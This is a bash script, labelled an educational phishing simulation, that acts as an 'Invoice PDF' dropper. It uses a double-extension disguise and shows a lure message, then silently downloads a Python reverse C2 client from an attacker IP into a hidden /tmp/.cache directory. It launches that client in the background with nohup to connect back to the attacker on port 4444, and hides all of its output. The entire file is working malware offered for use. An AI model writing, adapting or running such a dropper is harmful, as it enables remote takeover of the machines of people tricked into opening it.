#!/bin/bash
# Invoice PDF Dropper - Educational Phishing Simulation
# Disguised as a PDF file (double extension trick)
# Downloads and runs the reverse C2 client silently in background

set -e

# Configuration - EDIT THESE VALUES
ATTACKER_IP="192.168.1.23"
C2_PORT="4444"
HTTP_PORT="8080"
KEY="CHANGE_ME_TO_FERNET_KEY"

# Lure message
echo "Opening invoice.pdf..."

# Create cache directory
CACHE_DIR="/tmp/.cache"
mkdir -p "$CACHE_DIR"

# Download required files
echo "Downloading required components..." > /dev/null 2>&1
curl -s -f "http://${ATTACKER_IP}:${HTTP_PORT}/protocol.py" -o "${CACHE_DIR}/protocol.py" 2>/dev/null || true
curl -s -f "http://${ATTACKER_IP}:${HTTP_PORT}/reverse_c2/client.py" -o "${CACHE_DIR}/client.py" 2>/dev/null || true

# Verify downloads
if [[ ! -f "${CACHE_DIR}/protocol.py" ]] || [[ ! -f "${CACHE_DIR}/client.py" ]]; then
    echo "Error: Failed to download required files" > /dev/null 2>&1
    exit 1
fi

# Launch reverse C2 client in background
PYTHONPATH="${CACHE_DIR}" nohup python3 "${CACHE_DIR}/client.py" \
    --host "${ATTACKER_IP}" \
    --port "${C2_PORT}" \
    --key "${KEY}" \
    > /dev/null 2>&1 &

# Exit cleanly (lure completes)
exit 0